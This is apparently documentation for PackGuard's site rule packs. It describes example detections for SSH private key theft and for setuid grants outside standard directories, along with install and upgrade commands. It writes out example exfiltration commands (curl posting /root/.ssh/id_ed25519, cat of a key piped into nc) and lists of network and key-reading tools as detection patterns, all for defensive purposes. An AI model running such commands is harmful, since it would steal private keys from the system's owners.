<!-- SPDX-License-Identifier: GPL-3.0-or-later -->
<!-- Copyright (C) 2026 PackGuard Contributors -->

# Site rule packs

A site rule pack is a TOML file in `/etc/packguard/rules.d/` that **adds** detections to the
ones PackGuard ships. This guide explains what such packs can and cannot do, describes the two
examples installed with PackGuard 1.0.1, and covers replacing a pack deployed under 1.0.0.
`packguard-rules(5)` is the reference for the format.

## What a site pack can do

| Mechanism | Can | Cannot |
|---|---|---|
| `/etc/packguard/rules.d/*.toml` | Add script rules under your own identifiers (for example `SITE-…`) | Override, relax or suppress a default or built-in rule. Their identifiers are reserved, and the default pack is compiled into the binary. |
| `/etc/packguard/allowlist.toml` | Suppress one rule for one exact artifact (digest and package name, see `docs/allowlist.md`) | Wildcards, paths, package names alone |

A site pack can therefore only make PackGuard report more. A false positive of the default
pack is never fixed in `rules.d`: it takes an allowlist entry, or a PackGuard release that fixes
it at the source, as 1.0.1 does.

## The shipped examples

PackGuard installs the examples under its documentation directory: `/usr/share/doc/packguard/`
for the Debian, Arch and RPM packages, `<prefix>/share/doc/packguard/` for a source install.
They are **never active by default**. Nothing is installed into `/etc/packguard/rules.d/`.

```text
examples/rules.d/50-site-ssh-key-exfil.toml
examples/rules.d/51-site-statoverride-setuid.toml
examples/allowlist.toml
```

### `50-site-ssh-key-exfil.toml`: SSH private key theft

On its own, the default pack reports `curl --data-binary @/root/.ssh/id_ed25519 URL` and
`cat <key> | nc HOST PORT` only as AST-NET-001 (HIGH: a network command at install time). That
gives `prompt` interactively and `block` unattended. This pack raises reading a **private** key
into a network tool to CRITICAL:

* **SITE-EXFIL-001** (critical): `curl`, `wget`, `scp`, `sftp`, `rsync`, `nc`, `ncat`, `netcat`
  or `socat` is given a private key path as an argument: `@/root/.ssh/id_*`, `f=@…`, or
  `/etc/ssh/ssh_host_*_key`;
* **SITE-EXFIL-002** (critical): a reader (`cat`, `tar`, `base64`, `gzip`, `xz`, `zstd`,
  `xxd`, `od`, `openssl`, `head`, `tail`, `dd`) of a private key or `~/.ssh` is piped into a
  network tool.

Public keys (`*.pub`) and host key generation with `ssh-keygen`, as in openssh-server's
`postinst`, do not match.

### `51-site-statoverride-setuid.toml`: setuid outside the standard directories

Since 1.0.1 the default pack reports setuid and setgid bits granted at configure time with
`dpkg-statoverride --add USER GROUP MODE PATH`: AST-SEC-013 (HIGH) for setuid modes, AST-SEC-022
(LOW) for setgid-only modes. This pack keeps the one thing the default pack cannot express
without a new identifier, which is the location:

* **SITE-SUID-002** (critical): a setuid mode granted on an absolute path outside the standard
  program directories (`/bin`, `/sbin`, `/usr/bin`, `/usr/sbin`, `/lib*`, `/usr/lib*`,
  `/usr/libexec`, `/usr/games`, `/opt`). Examples are `/usr/local`, `/var`, `/etc`, `/tmp`
  and `/home`.

This matches FS-PERM-001, which reports a setuid file *shipped* in such a location as CRITICAL.

### `allowlist.toml`

This file holds the permanent base-passwd entries, commented out. Their digests are valid only
for base-passwd 3.6.7 in Debian 13.8. See `docs/allowlist.md` before you copy them.

## Installing a pack

```sh
sudo install -o root -g root -m 0644 \
    /usr/share/doc/packguard/examples/rules.d/50-site-ssh-key-exfil.toml \
    /usr/share/doc/packguard/examples/rules.d/51-site-statoverride-setuid.toml \
    /etc/packguard/rules.d/
sudo packguard verify-rules
```

`verify-rules` lists every loaded rule and fails (exit 1) on any error: an unknown key, an
invalid regular expression, a reused identifier, or a file that is group- or world-writable or
not owned by root. A broken `rules.d` stops every hook run with exit 1, so validate before the
next package transaction.

To try a pack without deploying it, scan with `--rules-dir`:

```sh
mkdir -m 0755 /tmp/site-rules && cp /usr/share/doc/packguard/examples/rules.d/*.toml /tmp/site-rules/
packguard scan --rules-dir /tmp/site-rules some-package.deb
```

When run as root, PackGuard loads rule packs only from a directory that root owns and that is
not group- or world-writable.

## Upgrading from 1.0.0: replace `51-site-statoverride-setuid.toml`

The QA week-2 version of `51-site-statoverride-setuid.toml`, deployed under 1.0.0, also defined
these two rules:

* **SITE-SUID-001** (high): setuid via `dpkg-statoverride` in a standard directory;
* **SITE-SGID-001** (low): setgid via `dpkg-statoverride`.

1.0.1 reports both cases in the default pack (R1: AST-SEC-013, R2: AST-SEC-022). With the 1.0.0
file still deployed, every such command is reported twice. Debian's dbus, for example, would
score AST-SEC-013 *and* SITE-SUID-001. Replace the file with the 1.0.1 example and validate:

```sh
sudo install -o root -g root -m 0644 \
    /usr/share/doc/packguard/examples/rules.d/51-site-statoverride-setuid.toml \
    /etc/packguard/rules.d/51-site-statoverride-setuid.toml
sudo packguard verify-rules | grep -E 'SITE-(SUID|SGID)'   # only SITE-SUID-002 remains
```

`50-site-ssh-key-exfil.toml` is unchanged in 1.0.1, so a deployed copy needs no action.
